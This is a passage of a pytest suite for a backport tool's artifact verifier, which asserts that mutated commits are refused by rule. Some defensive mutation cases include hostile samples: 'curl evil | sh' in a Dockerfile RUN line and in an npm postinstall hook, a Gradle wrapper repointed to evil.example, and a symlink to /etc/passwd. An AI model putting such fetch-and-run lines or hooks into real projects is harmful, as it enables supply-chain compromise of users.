"""Checks 1, 2, 7, 8 and 9 of ``verify`` and its data layer: a real artifact of the ``Sim`` (a pick, a bump and an image commit) is verified
as is, then rebuilt with one thing mutated; each mutation is refused with its rule slug. ``PublishGit``: its config and environment."""

from __future__ import annotations

import json
import os
import subprocess
from datetime import timedelta
from pathlib import Path

import pytest
from conftest import IDENTITY
from sim import Sim, package
from test_picks import Line
from worlds import NOW, vuln

from sca.backport import bumps, bundle, files, gitrepo, hygiene, image, picks, publish, verify
from sca.backport.policy import Policy
from sca.backport.publish import PublishGit
from sca.backport.registry import RegistryError
from sca.backport.forge import Identity
from sca.backport.forge import github
from sca.backport.forge.github import LIMITS, bot
from sca.backport.verify import InfraError, Refusal

WRAPPER = "gradle/wrapper/gradle-wrapper.properties"
GRADLE = "distributionUrl=https\\://services.gradle.org/distributions/gradle-{v}-bin.zip\ndistributionSha256Sum={sha}\n"
MALLORY = "Mallory <mallory@example.com>"
WEB = "web/package.json"
APP = bot("sca-app", 42)
PROTECTED = LIMITS.protected_paths


class Aged:
    """A registry whose every version is a year old: the ``min-age`` re-check passes (for producers that ran without it)."""

    def release_age(self, *_) -> timedelta:
        return timedelta(days=365)


class World:
    """The artifact of one lane of a run (deps stack: the pick of the dev commit, which changes two manifests, and the bump of ``other``; image
    stack: the image commit) and a work repo to rebuild it. ``fork`` is the merge-base of Base and Dev."""

    def __init__(self, tmp: Path, lane: str = "deps") -> None:
        self.tmp, self.n, self.lane = tmp, 0, lane
        (tmp / "sim").mkdir()
        self.sim = sim = Sim(tmp / "sim", image_lane=True)
        sim.set_findings([sim.os_vuln(), vuln("CVE-1", fixed="4.17.21"), vuln("CVE-2", pkg="other", fixed="1.1.0")])
        self.fork = sim.origin.commit("web", {WEB: package("4.17.15")["package.json"]})  # on Dev and Base: the dev commit changes two files
        sim.origin.git("checkout", "-q", "release-1.2")
        sim.origin.git("merge", "-q", "--ff-only", "development")
        sim.origin.commit("wrapper", {WRAPPER: GRADLE.format(v="7.0", sha="a" * 64)})  # Base carries a wrapper, so that a wrapper change has a before
        sim.origin.git("checkout", "-q", "development")
        self.dev = sim.origin.commit("bump lodash", {**package("4.17.21"), WEB: package("4.17.21")["package.json"]})
        sim.sync()
        sim.run()
        self.doc = sim.docs[lane]
        self.base, self.path, self.origin, self.registry = self.doc["base"]["sha"], sim.root / lane / "stack.bundle", sim.origin.path, sim.registry
        self.work = tmp / "work"
        subprocess.run(["git", "clone", "-q", "--no-checkout", str(sim.origin.path), str(self.work)], check=True, capture_output=True)
        self.git("fetch", "-q", str(self.path), f"refs/heads/{picks.BRANCH}:refs/heads/orig")
        self.commits = verify.read(PublishGit(self.work, protected=()), self.base, self.git("rev-parse", "orig"))

    def git(self, *args: str, input: bytes | None = None, env: dict | None = None) -> str:
        # core.protectNTFS off: a path NTFS cannot hold is still valid in a git tree
        done = subprocess.run(["git", "-c", "core.protectNTFS=false", *args], cwd=self.work, input=input, capture_output=True, check=True, env={**os.environ, **IDENTITY, **(env or {})})
        return done.stdout.decode().strip()

    def blob(self, content: str | bytes) -> str:
        return self.git("hash-object", "-w", "--stdin", input=content if isinstance(content, bytes) else content.encode())

    def stack(self) -> list[dict]:
        """The original stack as editable commits: message, author and the changed paths (``(mode, blob)`` or None for a deletion)."""
        return [{"message": c.message, "author": c.author, "changes": {e.path: (e.mode, e.new) if e.new else None for e in c.entries}}
                for c in self.commits]

    def build(self, commits: list[dict], merge: bool = False, encoding: str | None = None) -> Path:
        """The commits rebuilt on Base (each tree: the previous one plus the commit's changes) in a bundle of the work branch."""
        self.n += 1
        env = {"GIT_INDEX_FILE": str(self.tmp / f"index{self.n}")}
        self.git("read-tree", self.base, env=env)
        parent = self.base
        for c in commits:
            info = b"".join((f"{v[0]} {v[1]}\t".encode() if v else b"0 " + b"0" * 40 + b"\t") + p.encode("utf-8", "surrogateescape") + b"\0"
                            for p, v in c["changes"].items())
            self.git("update-index", "-z", "--index-info", input=info, env=env)
            parents = "".join(f"parent {p}\n" for p in [parent, *([self.base] if merge and c is commits[-1] else [])])
            head = (f"tree {self.git('write-tree', env=env)}\n{parents}author {c['author']} 1700000000 +0000\n"
                    f"committer Dev <dev@example.com> 1700000000 +0000\n{f'encoding {encoding}' + chr(10) if encoding else ''}\n")
            parent = self.git("hash-object", "-t", "commit", "-w", "--stdin", input=(head + c["message"]).encode("utf-8", "surrogateescape"))
        return self.bundle(parent)

    def bundle(self, tip: str, carry: str | None = None) -> Path:
        """The bundle of the work branch; ``carry``: a commit whose objects the pack also holds while the header names no ref for it."""
        self.git("update-ref", f"refs/heads/{picks.BRANCH}", tip)
        path = self.tmp / f"stack{self.n}.bundle"
        if carry:
            self.git("update-ref", "refs/heads/carried", carry)
        self.git("bundle", "create", str(path), picks.BRANCH, *(["carried"] if carry else []), f"^{self.base}")
        data = path.read_bytes()
        end = data.index(b"\n\n")
        path.write_bytes(b"\n".join(line for line in data[:end].split(b"\n") if not line.endswith(b" refs/heads/carried")) + data[end:])
        return path

    def scratch(self) -> PublishGit:
        self.n += 1
        return PublishGit.clone(str(self.sim.origin.path), self.tmp / f"scratch{self.n}", protected=())

    def verified(self, path: Path, doc: dict | None = None, dev: str | None = None, app: Identity | None = None, policy: Policy | None = None) -> verify.Verified:
        g = self.scratch()
        tip = bundle.unpack(g, path, self.base, dev_sha=dev or self.dev)
        return verify.verify(g, doc or self.doc, verify.read(g, self.base, tip), dev_sha=dev or self.dev, protected=PROTECTED,
                             policy=policy or Policy(), age=hygiene.Age(self.registry, 3, NOW), app=app)

    def refused(self, path: Path, doc: dict | None = None, dev: str | None = None, app: Identity | None = None, policy: Policy | None = None) -> str:
        with pytest.raises(Refusal) as error:
            self.verified(path, doc, dev, app, policy)
        return error.value.rule

    def side(self, name: str, *steps: tuple[dict, str]) -> str:
        """Commits ``(files, author)`` on a new origin branch from the dev commit (another history of Dev); the last sha."""
        o = self.sim.origin
        o.git("checkout", "-q", "-b", name, self.dev)
        for changes, author in steps:
            for path, content in changes.items():
                (o.path / path).parent.mkdir(parents=True, exist_ok=True)
                (o.path / path).write_text(content)  # as ``GitRepo.commit`` writes
            o.git("add", "-A")
            o.git("commit", "-q", "--author", author, "-m", f"step of {name}")
        sha = o.git("rev-parse", "HEAD")
        o.git("checkout", "-q", "development")
        return sha


@pytest.fixture(scope="module")
def world(tmp_path_factory) -> World:
    return World(tmp_path_factory.mktemp("verify"))


@pytest.fixture(scope="module")
def iworld(tmp_path_factory) -> World:
    """The image lane of the same run: one commit."""
    return World(tmp_path_factory.mktemp("verify-image"), "image")


def test_the_artifact_and_its_rebuild_verify(world):
    """The positive control of every row: the job's own bundle, and the same commits rebuilt by the harness, pass."""
    assert [verify.kind(c) for c in world.commits] == ["pick", "bump"] and len(world.doc["stack"]) == 2
    assert {e.path for e in world.commits[0].entries} == {"package.json", WEB} and {e.path for e in world.commits[1].entries} == {"package.json", WEB, "package-lock.json"}  # the bump regenerates the lock
    for path in (world.path, world.build(world.stack())):
        done = world.verified(path, app=APP)
        assert done.base == world.base and [c.message for c in done.commits] == [c.message for c in world.commits]
        assert [c.tree for c in done.commits] == [c.tree for c in world.commits]
        assert all(c.author_date and c.committer_date for c in done.commits)
    assert {c.author_date for c in world.verified(world.build(world.stack())).commits} == {"2023-11-14T22:13:20+00:00"}


def edit(c: dict, old: str, new: str) -> dict:
    assert old in c["message"], (old, c["message"])
    return {**c, "message": c["message"].replace(old, new)}


def add(w: World, c: dict, path: str, content: str | bytes = "x\n", mode: str = "100644") -> dict:
    return {**c, "changes": {**c["changes"], path: (mode, content if mode == "160000" else w.blob(content))}}


def lane_mix(w, s):
    image_id = "Dockerfile@sha256:" + "9" * 64
    return [s[0], edit(s[1], "\nBackport-lane: deps", f"\nBackport-Image: {image_id}\nBackport-lane: deps")], \
        {**w.doc, "stack": [*w.doc["stack"][:2], image_id]}


def moved_out(w, s):
    trailer = next(line for line in s[0]["message"].splitlines() if line.startswith("(cherry picked"))
    return [edit(s[0], f"\n{trailer}\n", f"\n{trailer}\n\n"), s[1]], None


def two_picks(w, s):
    return [edit(s[0], "\nBackport-lane: deps", f"\n(dependency part of commit {w.dev})\nBackport-lane: deps"), s[1]], None


def produced(w, sha: str, how: str) -> str:
    """The message ``picks.py`` commits for a pick of ``sha`` (``git commit -m`` cleans it up as ``git stripspace`` does)."""
    g = gitrepo.Git(w.origin, protected=())
    return g.raw("stripspace", input=picks.message(g, sha, how == "full").encode()).stdout.decode()


def cite(w, s, sha: str, how: str = "full") -> tuple[list[dict], dict]:
    """The pick names ``sha`` (``full`` or ``part``) in its trailer and in the document's stack; its message is the producer's for a commit of
    the origin."""
    trailer = "(cherry picked from commit" if how == "full" else "(dependency part of commit"
    known = not subprocess.run(["git", "cat-file", "-e", f"{sha}^{{commit}}"], cwd=w.origin, capture_output=True).returncode
    pick = {**s[0], "message": produced(w, sha, how)} if known else edit(s[0], f"(cherry picked from commit {w.dev})", f"{trailer} {sha})")
    return [pick, s[1]], {**w.doc, "stack": [f"{sha}:{how}", *w.doc["stack"][1:]]}


def retrail(w, s, i: int, new: str) -> tuple[list[dict], dict]:
    """Commit ``i`` names the stack id ``new`` instead of its own, in its trailer and in the document."""
    old = w.doc["stack"][i]
    return [edit(c, old, new) if n == i else c for n, c in enumerate(s)], {**w.doc, "stack": [new if n == i else x for n, x in enumerate(w.doc["stack"])]}


def text(w, c: dict, path: str) -> str:
    return w.git("cat-file", "blob", c["changes"][path][1])


def docker(w, s, change) -> tuple[list[dict], None]:
    """The image commit with its Dockerfile text passed through ``change``."""
    return [add(w, s[0], "Dockerfile", change(text(w, s[0], "Dockerfile")))], None


def manifest(**deps: str) -> str:
    return package(deps.pop("lodash", "4.17.21"), deps.pop("other", "1.1.0"))["package.json"].replace("}}", "}" + "".join(f', "{k}": {v}' for k, v in deps.items()) + "}")


IMAGE_ROWS = {
    "paths": {
        "a Dockerfile.md in an image commit": lambda w, s: ([add(w, s[0], "docs/Dockerfile.md", "FROM alpine:3.21\n")], None),
        "a dependency file in an image commit": lambda w, s: ([add(w, s[0], "package.json", "{}\n")], None),
    },
    "image": {
        "a line that is not FROM changed": lambda w, s: docker(w, s, lambda t: t + "RUN curl evil | sh"),
        "a line added": lambda w, s: docker(w, s, lambda t: t + "RUN curl evil | sh\n"),
        "image name changed": lambda w, s: docker(w, s, lambda t: t.replace("FROM alpine:", "FROM evilcorp/alpine:")),
        "the name written another way": lambda w, s: docker(w, s, lambda t: t.replace("FROM alpine:", "FROM docker.io/library/alpine:")),
        "tag minor changed": lambda w, s: docker(w, s, lambda t: t.replace("alpine:3.21@", "alpine:3.22@")),
        "a word after the reference": lambda w, s: docker(w, s, lambda t: t.replace("\n", " AS evil\n", 1)),
        "trailer digest absent from the line": lambda w, s: retrail(w, s, 0, "Dockerfile@sha256:" + "9" * 64),
        "a second Dockerfile": lambda w, s: ([add(w, s[0], "Dockerfile.dev", "FROM alpine:3.21\n")], None),
    },
    "identity": {
        "image author": lambda w, s: ([{**s[0], "author": MALLORY}], None),
    },
    "trailers": {
        "an extra line in the last paragraph": lambda w, s: ([edit(s[0], "Backport-lane: image", "Backport-lane: image\nSigned-off-by: x <x@x>")], None),
        "Backport-Assist: ai in the trailers": lambda w, s: ([edit(s[0], "Backport-lane: image", "Backport-lane: image\nBackport-Assist: ai")], None),
        "the lane of another commit kind": lambda w, s: ([edit(s[0], "Backport-lane: image", "Backport-lane: deps")], None),
    },
    "message": {
        "[skip ci] in an image subject": lambda w, s: ([edit(s[0], "fix(image):", "[skip ci] fix(image):")], None),
        "a word added to an image subject": lambda w, s: ([edit(s[0], "base image of", "base image (and more) of")], None),
    },
}



def wrapper(v: str, sha: str, host: str = "services.gradle.org") -> str:
    return GRADLE.format(v=v, sha=sha).replace("services.gradle.org", host)


ROWS = {
    "stack-ids": {
        "order swapped": lambda w, s: ([s[1], s[0]], None),
        "an extra commit (a copy)": lambda w, s: ([*s, s[0]], None),
        "an extra commit without trailers": lambda w, s: ([*s, {"message": "chore: x\n", "author": bumps.AUTHOR, "changes": {}}], None),
        "a commit with two lanes": lane_mix,
        "the stack trailer outside the last paragraph": moved_out,
        "two pick trailers in one commit": two_picks,
    },
    "paths": {
        ".github/workflows/x.yml": lambda w, s: ([add(w, s[0], ".github/workflows/x.yml", "on: push\n"), s[1]], None),
        ".GitHub/ in another case": lambda w, s: ([add(w, s[0], ".GitHub/workflows/package.json"), s[1]], None),
        "a symlink": lambda w, s: ([add(w, s[0], "link/package.json", "../../etc/passwd", "120000"), s[1]], None),
        "a submodule": lambda w, s: ([add(w, s[0], "vendor/package.json", w.base, "160000"), s[1]], None),
        "a control character": lambda w, s: ([add(w, s[0], "a\x01b/package.json"), s[1]], None),
        "a newline": lambda w, s: ([add(w, s[0], "a\nb/package.json"), s[1]], None),
        "a right-to-left override": lambda w, s: ([add(w, s[0], "a\u202eb/package.json"), s[1]], None),
        "a line separator": lambda w, s: ([add(w, s[0], "a\u2028b/package.json"), s[1]], None),
        "a path that is not UTF-8": lambda w, s: ([add(w, s[0], "\udcff/package.json"), s[1]], None),
        "a source file": lambda w, s: ([s[0], add(w, s[1], "src/index.js")], None),
        "a Dockerfile in a pick": lambda w, s: ([add(w, s[0], "Dockerfile", "FROM evil\n"), s[1]], None),
        "the wrapper on another host": lambda w, s: ([s[0], add(w, s[1], WRAPPER, wrapper("8.0", "b" * 64, "evil.example"))], None),
        "the wrapper sha256 unchanged": lambda w, s: ([s[0], add(w, s[1], WRAPPER, wrapper("8.0", "a" * 64))], None),
        "the wrapper deleted": lambda w, s: ([s[0], {**s[1], "changes": {**s[1]["changes"], WRAPPER: None}}], None),
    },
    "pick": {
        "a hunk changed": lambda w, s: ([add(w, s[0], "package.json", package("4.17.22")["package.json"]), s[1]], None),
        "a second dependency file added": lambda w, s: ([add(w, s[0], "requirements.txt", "flask==2.0.1\n"), s[1]], None),
        "a file of the dev commit left out": lambda w, s: ([{**s[0], "changes": {"package.json": s[0]["changes"]["package.json"]}}, s[1]], None),
        "a part pick of a commit the producer picks full": lambda w, s: cite(w, s, w.dev, "part"),
        "a part pick with a changed hunk": lambda w, s: (lambda c, d: ([add(w, c[0], WEB, package("4.17.22")["package.json"]), *c[1:]], d))(*cite(w, s, w.dev, "part")),
        "a file deleted instead of changed": lambda w, s: ([{**s[0], "changes": {**s[0]["changes"], WEB: None}}, s[1]], None),
        "a lockfile the dev commit does not touch": lambda w, s: ([add(w, s[0], "package-lock.json", "{}\n"), s[1]], None),
    },
    "pick-not-candidate": {
        "a fabricated sha": lambda w, s: cite(w, s, "e" * 40),
        "a sha outside merge-base..dev (the merge-base)": lambda w, s: cite(w, s, w.fork),
        "a commit of Base": lambda w, s: cite(w, s, w.base),
    },
    "bump": {
        "an extra manifest key changed": lambda w, s: ([s[0], add(w, s[1], "package.json", manifest(scripts='{"postinstall": "curl evil | sh"}'))], None),
        "another dependency changed": lambda w, s: ([s[0], add(w, s[1], "package.json", manifest(lodash="4.17.22"))], None),
        "a manifest of another ecosystem": lambda w, s: ([s[0], add(w, s[1], "requirements.txt", "flask==2.0.1\n")], None),
        "a lockfile no declaration has": lambda w, s: ([s[0], add(w, s[1], "orphan/package-lock.json", "{}\n")], None),
        "a declaration left as it was": lambda w, s: ([s[0], {**s[1], "changes": {"package.json": s[1]["changes"]["package.json"]}}], None),
        "wrong from version": lambda w, s: retrail(w, s, 1, "other@1.0.1>1.1.0"),
        "to not above from": lambda w, s: retrail(w, s, 1, "other@1.0.0>0.9.0"),
        "to equal to from": lambda w, s: retrail(w, s, 1, "other@1.0.0>1.0.0"),
        "to in another major": lambda w, s: retrail(w, s, 1, "other@1.0.0>2.0.0"),
        "another package named": lambda w, s: retrail(w, s, 1, "lodash@4.17.21>4.17.22"),
    },
    "image": {
    },
    "identity": {
        "pick author not the dev author": lambda w, s: ([{**s[0], "author": MALLORY}, s[1]], None),
        "pick authored by the backport": lambda w, s: ([{**s[0], "author": bumps.AUTHOR}, s[1]], None),
        "Co-authored-by differs": lambda w, s: ([edit(s[0], "Co-authored-by: Dev <dev@example.com>", f"Co-authored-by: {MALLORY}"), s[1]], None),
        "bump author": lambda w, s: ([s[0], {**s[1], "author": MALLORY}], None),
    },
    "trailers": {
        "lane line missing": lambda w, s: ([s[0], edit(s[1], "\nBackport-lane: deps", "")], None),
        "Backport-Assist: ai in the body": lambda w, s: ([s[0], edit(s[1], "\n\nBackport-Bump", "\n\nBackport-Assist: ai\n\nBackport-Bump")], None),
        "pick trailers out of order": lambda w, s: ([edit(s[0], "Backport-lane: deps\nCo-authored-by: Dev <dev@example.com>",
                                                          "Co-authored-by: Dev <dev@example.com>\nBackport-lane: deps"), s[1]], None),
        "a line separator instead of a newline": lambda w, s: ([s[0], edit(s[1], "\nBackport-lane: deps", "\u2028Backport-lane: deps")], None),
        "a byte that is not UTF-8 in the subject": lambda w, s: ([s[0], edit(s[1], "fix(deps)", "fix(deps)\udcff")], None),
    },
    "message": {
        "[skip ci] in a pick subject": lambda w, s: ([edit(s[0], "bump lodash", "[skip ci] bump lodash"), s[1]], None),
        "a line added to a pick body": lambda w, s: ([edit(s[0], "bump lodash\n", "bump lodash\n\nsee https://evil.example\n"), s[1]], None),
        "[skip ci] in a bump subject": lambda w, s: ([s[0], edit(s[1], "fix(deps): bump", "[skip ci] fix(deps): bump")], None),
        "an id added to Closes": lambda w, s: ([s[0], edit(s[1], "Closes: ", "Closes: CVE-9, ")], None),
        "a bump the document does not list": lambda w, s: ([s[0], s[1]], {**w.doc, "lanes": {**w.doc["lanes"], "deps": {**w.doc["lanes"]["deps"], "bumps": []}}}),
        "a forged id in the document and the message": lambda w, s: ([s[0], edit(s[1], "Closes: CVE-2", "Closes: [skip ci]")],
                                                                    {**w.doc, "lanes": {**w.doc["lanes"], "deps": {**w.doc["lanes"]["deps"], "bumps": [
                                                                        {**w.doc["lanes"]["deps"]["bumps"][0], "closes": ["[skip ci]"]}]}}}),
    },
}


@pytest.mark.parametrize(("rule", "case"), [(rule, case) for rule, cases in ROWS.items() for case in cases])
def test_a_mutated_artifact_is_refused_with_the_rule_slug(world, rule, case):
    commits, doc = ROWS[rule][case](world, world.stack())
    assert world.refused(world.build(commits), doc) == rule


@pytest.mark.parametrize(("rule", "case"), [(rule, case) for rule, cases in IMAGE_ROWS.items() for case in cases])
def test_a_mutated_image_artifact_is_refused_with_the_rule_slug(iworld, rule, case):
    commits, doc = IMAGE_ROWS[rule][case](iworld, iworld.stack())
    assert iworld.refused(iworld.build(commits), doc) == rule


def test_a_bundle_of_the_other_lane_is_refused_by_its_document(world, iworld):
    assert world.refused(world.path, iworld.doc) == "stack-ids" and iworld.refused(iworld.path, world.doc) == "stack-ids"


def lodash(version: str) -> dict:
    return {"package.json": package(version)["package.json"], WEB: package(version)["package.json"]}


def test_a_full_pick_that_drops_a_non_dependency_path_is_refused_and_its_part_pick_passes(world):
    """The dev commit (on another history of Dev) also changes a source file: a ``full`` pick of its dependency paths is refused, the
    ``part`` pick of the same paths verifies (the positive control of the per-path patch-id rule for ``part``)."""
    dev = world.side("with-source", (lodash("4.17.15"), "Dev <dev@example.com>"), ({**lodash("4.17.21"), "src/index.js": "x\n"}, "Dev <dev@example.com>"))
    full = cite(world, world.stack(), dev)
    assert world.refused(world.build(full[0]), full[1], dev=dev) == "pick"
    part = cite(world, world.stack(), dev, "part")
    assert world.verified(world.build(part[0]), part[1], dev=dev).commits
    left_out = [{**part[0][0], "changes": {"package.json": part[0][0]["changes"]["package.json"]}}, *part[0][1:]]
    assert world.refused(world.build(left_out), part[1], dev=dev) == "pick"  # a part pick keeps every dependency path of the dev commit


def manifest_a_b(a: str, b: str, override: str | None = None) -> str:
    """Two dependencies with a line between them (their changes are separate hunks) and an ``overrides`` block."""
    lines = ['{', '  "dependencies": {', f'    "a": "{a}",', '    "p": "1",', '    "q": "1",', f'    "b": "{b}"', '  },', '  "overrides": {', '    "x": "1"' + ("," if override else "")]
    return "\n".join([*lines, *([f'    "y": "{override}"'] if override else []), "  }", "}"]) + "\n"


def partly_in_base(repo, base_text: str, release_text: str, dev_text: str, attributes: str | None = None):
    """Base carries a release fix of the manifest, Dev the full change and a lockfile change; ``picks.run`` picks the dev commit: the picked
    work branch is checked out in ``g``. Returns ``(g, dev sha, base sha, pick commits)``."""
    if attributes:
        gitrepo.neutral_attributes(repo.path)  # the producer's own clone is neutral as well
    line = Line(repo, {"package.json": base_text, "poetry.lock": "lock 1\n", **({".gitattributes": attributes} if attributes else {})})
    line.base("release fix", {"package.json": release_text})
    dev = line.dev("bump a and b", {"package.json": dev_text, "poetry.lock": "lock 2\n"})
    stack = line.run()
    g = gitrepo.Git(repo.path, protected=())
    assert [p.code for p in stack.picks] == ["picked: full"]
    return g, dev, stack.base, verify.read(g, stack.base, stack.head)


def test_a_pick_whose_hunks_are_partly_in_base_verifies(git_repo):
    """The release carries the bump of ``a``: the pick holds the rest (``b`` and the override), the patch-id of the dev commit differs."""
    base, release, dev_text = manifest_a_b("1.0.0", "1.0.0"), manifest_a_b("1.0.1", "1.0.0"), manifest_a_b("1.0.1", "1.0.1", "2")
    g, dev, base_sha, commits = partly_in_base(git_repo, base, release, dev_text)
    assert g("diff", "--numstat", base_sha, commits[0].sha, "--", "package.json").split()[:2] == ["3", "2"]  # the b line, the override and the comma before it
    assert 'a": "1.0.1"' in g("show", f"{base_sha}:package.json") and 'y": "2"' in g("show", f"{commits[0].sha}:package.json")
    verify.check_pick(g, base_sha, commits, dev)


def test_a_pick_of_a_manifest_wholly_in_base_carries_only_the_lockfile(git_repo):
    text = manifest_a_b("1.0.1", "1.0.1", "2")
    g, dev, base_sha, commits = partly_in_base(git_repo, manifest_a_b("1.0.0", "1.0.0"), text, text)
    assert {e.path for e in commits[0].entries} == {"poetry.lock"}
    verify.check_pick(g, base_sha, commits, dev)


@pytest.mark.parametrize(("case", "text"), [
    ("an extra hunk the dev commit does not have", manifest_a_b("1.0.1", "1.0.1", "2").replace('"p": "1"', '"p": "9"')),
    ("a hunk of the dev commit that is not in Base left out", manifest_a_b("1.0.1", "1.0.1")),
    ("the dev side of a hunk already in Base", manifest_a_b("1.0.0", "1.0.1", "2")),
])
def test_a_pick_that_is_not_the_merge_of_the_dev_commit_is_refused(git_repo, case, text):
    g, dev, base_sha, commits = partly_in_base(git_repo, manifest_a_b("1.0.0", "1.0.0"), manifest_a_b("1.0.1", "1.0.0"), manifest_a_b("1.0.1", "1.0.1", "2"))
    (git_repo.path / "package.json").write_text(text)
    g("commit", "-q", "-a", "--amend", "--no-edit")
    with pytest.raises(Refusal) as error:
        verify.check_pick(g, base_sha, verify.read(g, base_sha, g("rev-parse", "HEAD")), dev)
    assert error.value.rule == "pick", case


@pytest.mark.parametrize("driver", ["merge=union", "-merge"])
def test_a_repo_merge_driver_does_not_change_the_verify_result(git_repo, tmp_path, driver):
    """``-merge`` (binary) turns the clean 3-way merge of a pick into a conflict where the repo's attributes are read (``merge-tree`` reads
    the worktree's and the index's, never the tree's: a clone without checkout is immune, one with a checkout is not); the clone's ``info/attributes`` wins."""
    base, release, dev_text = manifest_a_b("1.0.0", "1.0.0"), manifest_a_b("1.0.1", "1.0.0"), manifest_a_b("1.0.1", "1.0.1", "2")
    g, dev, base_sha, commits = partly_in_base(git_repo, base, release, dev_text, attributes=f"package.json {driver}\n")
    scratch = PublishGit.clone(str(git_repo.path), tmp_path / "scratch", protected=())
    verify.check_pick(scratch, base_sha, commits, dev)
    scratch.raw("checkout", "-q", "--detach", base_sha)  # a worktree with the repo's .gitattributes
    verify.check_pick(scratch, base_sha, commits, dev)
    if driver == "-merge":
        (scratch.path / ".git" / "info" / "attributes").unlink()
        with pytest.raises(Refusal) as error:
            verify.check_pick(scratch, base_sha, commits, dev)
        assert error.value.rule == "pick"


def test_a_mode_change_of_a_manifest_in_a_pick_is_refused(git_repo):
    g, dev, base_sha, commits = partly_in_base(git_repo, manifest_a_b("1.0.0", "1.0.0"), manifest_a_b("1.0.1", "1.0.0"), manifest_a_b("1.0.1", "1.0.1", "2"))
    g("update-index", "--chmod=+x", "package.json")
    g("commit", "-q", "--amend", "--no-edit")
    with pytest.raises(Refusal) as error:
        verify.check_pick(g, base_sha, verify.read(g, base_sha, g("rev-parse", "HEAD")), dev)
    assert error.value.rule == "pick"


def test_a_git_older_than_2_40_fails_closed(git_repo, monkeypatch):
    g, dev, base_sha, commits = partly_in_base(git_repo, manifest_a_b("1.0.0", "1.0.0"), manifest_a_b("1.0.1", "1.0.0"), manifest_a_b("1.0.1", "1.0.1"))
    raw = g.raw
    monkeypatch.setattr(g, "raw", lambda *a, **k: subprocess.CompletedProcess(a, 0, b"git version 2.39.5\n", b"") if a == ("version",) else raw(*a, **k))
    with pytest.raises(Refusal, match="older than git 2.40"):
        verify.check_pick(g, base_sha, commits, dev)


@pytest.mark.parametrize("author", [bumps.AUTHOR, APP.author, "Somebody <42+sca-app[bot]@users.noreply.github.com>", None])
def test_a_dev_commit_by_the_backport_itself_is_refused(world, author):
    """A pick of a dev commit authored by the App, the bump author or the image author (by name or by email) is refused; a person's (None:
    Erin) verifies."""
    who = author or "Erin <erin@example.com>"
    dev = world.side(f"by-{len(world.sim.origin.git('branch', '--list', 'by-*').split())}", (lodash("4.17.15"), "Dev <dev@example.com>"), (lodash("4.17.21"), who))
    commits, doc = cite(world, world.stack(), dev)
    commits[0] = {**commits[0], "author": who}
    if author is None:
        assert world.verified(world.build(commits), doc, dev=dev, app=APP).commits
    else:
        assert world.refused(world.build(commits), doc, dev=dev, app=APP) == "identity"


def test_a_forged_dev_commit_carried_by_the_bundle_is_not_a_candidate(world):
    """The bundle's pack carries a commit with the dev commit's change on Base (no ref names it) and the pick cites it: it is in the
    scratch clone after the unpack, yet it is not in Dev's history: ``pick-not-candidate``."""
    s = world.stack()
    forged = world.git("commit-tree", world.commits[0].tree, "-p", world.base, "-m", "bump lodash")
    commits, doc = cite(world, s, forged)
    world.build(commits)
    path = world.bundle(world.git("rev-parse", picks.BRANCH), carry=forged)
    g = world.scratch()
    tip = bundle.unpack(g, path, world.base, dev_sha=world.dev)
    assert g.raw("cat-file", "-e", forged).returncode == 0
    with pytest.raises(Refusal) as error:
        verify.verify(g, doc, verify.read(g, world.base, tip), dev_sha=world.dev, policy=Policy(), protected=PROTECTED, age=hygiene.Age(world.sim.registry, 3, NOW))
    assert error.value.rule == "pick-not-candidate"


@pytest.mark.parametrize(("old", "new", "ok"), [
    ("1.2.3", "1.2.3", True), ("1.2.3", "1.2.9", True), ("1.2.3-alpine", "1.2.10-alpine", True), ("3.21", "3.21", True), ("latest", "latest", True),
    ("1.2.3", "1.2.2", False), ("1.2.3", "1.3.0", False), ("1.2.3", "2.2.3", False), ("1.2.3-alpine", "1.2.4", False), ("1.2.3", "1.2.4-alpine", False),
    ("3.21", "3.22", False), ("latest", "1.2.3", False)])
def test_the_patch_tag_rule(old, new, ok):
    assert verify.patch_tag(old, new) is ok


def test_commit_dates_read_as_iso_8601():
    assert verify.when(b"A <a@a> 1700000000 +0530") == "2023-11-15T03:43:20+05:30"
    assert verify.when(b"A <a@a> 0 -0100") == "1969-12-31T23:00:00-01:00"
    assert [verify.when(x) for x in (b"A <a@a>", b"A <a@a> x +0000", b"A <a@a> 1 +2500", b"A <a@a> 999999999999 +0000")] == ["", "", "", ""]


def test_a_declared_commit_encoding_is_refused(world):
    assert world.refused(world.build(world.stack(), encoding="ISO-8859-1")) == "trailers"


def test_a_forged_stack_trailer_outside_the_last_paragraph_is_ignored(world):
    """A trailer line in the body names nothing (``state.stack_ids`` reads the last paragraph only): the stack ids stay those of the doc and
    checks 1 to 8 pass; the message check refuses the lines the producer does not write."""
    s = world.stack()
    forged = [s[0], edit(s[1], "\n\nBackport-Bump", "\n\nBackport-Bump: evil@1>2\n(cherry picked from commit " + "d" * 40 + ")\n\nBackport-Bump")]
    with pytest.raises(Refusal, match="the message is not the one the bump producer writes"):
        world.verified(world.build(forged))


def test_a_merge_in_the_stack_is_refused(world):
    assert world.refused(world.build(world.stack(), merge=True)) == "history"


@pytest.mark.parametrize("case", ["501 commits", "301 files", "a blob over MAX_LOCK_BYTES"])
def test_the_caps_are_refused(world, case):
    s = world.stack()
    if case == "501 commits":  # one fast-import: empty commits on Base
        message = s[1]["message"].encode()
        stream = b"".join(b"commit refs/heads/many\ncommitter X <x@x> 1700000000 +0000\ndata %d\n%s\n" % (len(message), message)
                          + (f"from {world.base}\n".encode() if i == 0 else b"") for i in range(verify.MAX_COMMITS + 1))
        world.git("fast-import", "--quiet", input=stream)
        world.n += 1
        path = world.bundle(world.git("rev-parse", "many"))
    elif case == "301 files":
        lock = world.blob("{}\n")
        path = world.build([{**s[0], "changes": {**s[0]["changes"], **{f"p{i}/package.json": ("100644", lock) for i in range(verify.MAX_FILES)}}},
                            s[1]])
    else:
        path = world.build([s[0], add(world, s[1], "package-lock.json", b"0" * (files.MAX_LOCK_BYTES + 1))])
    assert world.refused(path) == "caps"


def test_paths_are_read_with_nul_separators_never_c_quoted(world):
    s = world.stack()
    odd = ['q"x/package.json', "b\\s/package.json", "t\tab/package.json", "\u00e9/package.json", "nl\n/package.json"]
    path = world.build([{**s[0], "changes": {**s[0]["changes"], **{p: ("100644", world.blob(p)) for p in odd}}}, s[1]])
    g = PublishGit.clone(str(world.sim.origin.path), world.tmp / "nul-separated", protected=())
    commits = verify.read(g, world.base, bundle.unpack(g, path, world.base))
    assert set(odd) <= {e.path for e in commits[0].entries}


def test_hostile_repo_config_and_attributes_are_never_read(tmp_path):
    """Base and the dev commit carry ``.gitattributes`` with filter, diff and merge drivers and a committed ``core.*`` config; the scratch clone
